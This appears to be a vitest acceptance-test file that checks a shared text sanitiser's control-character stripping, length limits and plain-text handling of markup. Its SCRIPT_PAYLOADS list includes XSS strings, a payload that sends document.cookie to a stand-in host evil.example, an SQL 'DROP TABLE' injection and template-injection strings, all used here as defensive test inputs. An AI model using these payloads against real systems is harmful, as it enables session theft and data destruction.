/**
 * F01 — Untrusted free text acceptance tests (REQ-F01-9, AC-F01-8).
 *
 * Written from the feature card only. Covers the full C0/C1 control range, the
 * `max` boundary (validation error, never silent truncation), and the
 * XSS/script-payload contract: HTML stays plain text, is neither escaped nor
 * removed, and is never evaluated. Deterministic: seeded synthetic strings.
 */
import { describe, expect, it } from 'vitest';

import { safeTextSchema, stripControlChars } from '../../../packages/shared/src/text';

import { mulberry32 } from './helpers';

const NON_STRINGS: unknown[] = [42, 0, null, undefined, {}, [], true, ['note'], 10n];

/**
 * True when `text` still contains a control character the contract strips:
 * C0 (0x00-0x1F) except `\n`/`\t`, plus DEL (0x7F) and C1 (0x80-0x9F).
 */
function hasBannedControlChar(text: string): boolean {
  for (const char of text) {
    const code = char.codePointAt(0) ?? 0;
    if (code === 0x09 || code === 0x0a) continue;
    if (code <= 0x1f || (code >= 0x7f && code <= 0x9f)) return true;
  }
  return false;
}

const SCRIPT_PAYLOADS = [
  '<script>alert(1)</script>',
  '<SCRIPT SRC=//evil.example/x.js></SCRIPT>',
  '<img src=x onerror="alert(1)">',
  '"><script>fetch("https://evil.example?c="+document.cookie)</script>',
  "'; DROP TABLE users; --",
  '<svg/onload=alert(1)>',
  '{{constructor.constructor("alert(1)")()}}',
  '${process.env.API_KEY}',
];

describe('REQ-F01-9 — stripControlChars removes C0 and C1 control characters', () => {
  it('removes every C0 control character except \\n (0x0A) and \\t (0x09)', () => {
    for (let code = 0x00; code <= 0x1f; code += 1) {
      const char = String.fromCharCode(code);
      const kept = code === 0x0a || code === 0x09;
      const input = `a${char}b`;
      const output = stripControlChars(input);
      expect(output, `U+${code.toString(16).padStart(4, '0')}`).toBe(kept ? input : 'ab');
    }
  });

  it('removes DEL (0x7F) and every C1 control character (0x80-0x9F)', () => {
    for (let code = 0x7f; code <= 0x9f; code += 1) {
      const char = String.fromCharCode(code);
      expect(stripControlChars(`a${char}b`), `U+${code.toString(16)}`).toBe('ab');
    }
  });

  it('keeps printable ASCII (0x20-0x7E) byte-identical', () => {
    let printable = '';
    for (let code = 0x20; code <= 0x7e; code += 1) {
      printable += String.fromCharCode(code);
    }
    expect(stripControlChars(printable)).toBe(printable);
  });

  it('keeps non-ASCII / emoji / accented text unchanged', () => {
    const samples = ['café', '日本語のテキスト', '🏃‍♀️ 10 km', 'naïve résumé', '→ ↑ × ÷', '\u00a0'];
    for (const sample of samples) {
      expect(stripControlChars(sample), sample).toBe(sample);
    }
  });

  it('removes a lone surrogate-free null byte and nested control sequences', () => {
    expect(stripControlChars('\u0000')).toBe('');
    expect(stripControlChars('a\u0000\u0007\u001b\u007fb')).toBe('ab');
    expect(stripControlChars('\u0001\u0002\u0003')).toBe('');
    expect(stripControlChars('\u009b31mred')).toBe('31mred');
  });

  it('keeps newlines and tabs so multi-line notes survive', () => {
    const note = 'line 1\nline 2\tindented\n\nline 4';
    expect(stripControlChars(note)).toBe(note);
  });

  it('is idempotent and never lengthens its input', () => {
    const next = mulberry32(112358);
    for (let index = 0; index < 500; index += 1) {
      let input = '';
      const length = Math.floor(next() * 40);
      for (let pos = 0; pos < length; pos += 1) {
        input += String.fromCharCode(Math.floor(next() * 0x100));
      }
      const once = stripControlChars(input);
      expect(once.length).toBeLessThanOrEqual(input.length);
      expect(stripControlChars(once)).toBe(once);
      expect(hasBannedControlChar(once), 'residual control char').toBe(false);
    }
  });

  it('does not remove, escape or alter HTML markup (plain text by contract)', () => {
    for (const payload of SCRIPT_PAYLOADS) {
      expect(stripControlChars(payload), payload).toBe(payload);
    }
  });
});

describe('AC-F01-8 — safeTextSchema(max) length boundary (validates, never truncates)', () => {
  it('accepts a string of exactly `max` characters, unchanged', () => {
    const value = 'a'.repeat(200);
    const parsed = safeTextSchema(200).safeParse(value);
    expect(parsed.success).toBe(true);
    expect(parsed.data).toBe(value);
    expect(parsed.data).toHaveLength(200);
  });

  it('rejects 201 and 500 characters instead of truncating', () => {
    const schema = safeTextSchema(200);
    for (const length of [201, 500, 5000]) {
      const result = schema.safeParse('a'.repeat(length));
      expect(result.success, `length ${length}`).toBe(false);
      if (!result.success) {
        expect(result.error.issues.length).toBeGreaterThan(0);
        expect(result.error.issues[0]?.message.trim().length ?? 0).toBeGreaterThan(0);
      }
    }
  });

  it('checks the raw input length before stripping (201 raw chars with control chars fails)', () => {
    const value = `${'a'.repeat(198)}\u0000\u0007\u001b`;
    expect(value).toHaveLength(201);
    expect(safeTextSchema(200).safeParse(value).success).toBe(false);
  });

  it('accepts 200 raw chars containing control characters and strips them', () => {
    const value = `${'a'.repeat(197)}\u0000\u0007\u001b`;
    expect(value).toHaveLength(200);
    const parsed = safeTextSchema(200).safeParse(value);
    expect(parsed.success).toBe(true);
    expect(parsed.data).toBe('a'.repeat(197));
  });

  it('honours the per-call maximum (0, 1, 500)', () => {
    expect(safeTextSchema(0).safeParse('').success).toBe(true);
    expect(safeTextSchema(0).safeParse('a').success).toBe(false);
    expect(safeTextSchema(1).safeParse('a').success).toBe(true);
    expect(safeTextSchema(1).safeParse('ab').success).toBe(false);
    expect(safeTextSchema(500).safeParse('a'.repeat(500)).success).toBe(true);
    expect(safeTextSchema(500).safeParse('a'.repeat(501)).success).toBe(false);
  });

  it('accepts the empty string', () => {
    const parsed = safeTextSchema(200).safeParse('');
    expect(parsed.success).toBe(true);
    expect(parsed.data).toBe('');
  });

  it('rejects every non-string input', () => {
    for (const value of NON_STRINGS) {
      expect(safeTextSchema(200).safeParse(value).success, String(value)).toBe(false);
    }
  });
});

describe('AC-F01-8 — safeTextSchema strips control characters on accept', () => {
  const schema = safeTextSchema(200);

  it('strips \\u0000, \\u0007, \\u001b and \\u007f', () => {
    const parsed = schema.safeParse('a\u0000b\u0007c\u001bd\u007fe');
    expect(parsed.success).toBe(true);
    expect(parsed.data).toBe('abcde');
  });

  it('strips C1 control characters but keeps \\n and \\t', () => {
    const parsed = schema.safeParse('line1\nline2\tend\u0085\u009b');
    expect(parsed.success).toBe(true);
    expect(parsed.data).toBe('line1\nline2\tend');
  });

  it('accepts HTML / script payloads as plain text and returns them unchanged', () => {
    for (const payload of SCRIPT_PAYLOADS) {
      const parsed = schema.safeParse(payload);
      expect(parsed.success, payload).toBe(true);
      expect(parsed.data, payload).toBe(payload);
      // No escaping: the stored value is the original text, not entities.
      expect(parsed.data).not.toContain('&lt;');
      expect(parsed.data).not.toContain('&amp;');
    }
  });

  it('script payload wrapped in control characters keeps the markup and drops the controls', () => {
    const parsed = schema.safeParse('\u0000<script>alert(1)</script>\u001b');
    expect(parsed.success).toBe(true);
    expect(parsed.data).toBe('<script>alert(1)</script>');
  });

  it('every accepted seeded value has no control characters and never exceeds max (1,000 cases)', () => {
    const next = mulberry32(987654);
    for (let index = 0; index < 1000; index += 1) {
      const length = Math.floor(next() * 220);
      let input = '';
      for (let pos = 0; pos < length; pos += 1) {
        input += String.fromCharCode(Math.floor(next() * 0x100));
      }
      const result = schema.safeParse(input);
      if (length > 200) {
        expect(result.success, `raw length ${length}`).toBe(false);
        continue;
      }
      expect(result.success, `raw length ${length}`).toBe(true);
      if (result.success) {
        expect(result.data.length).toBeLessThanOrEqual(200);
        expect(hasBannedControlChar(result.data), 'control char survived validation').toBe(false);
      }
    }
  });
});
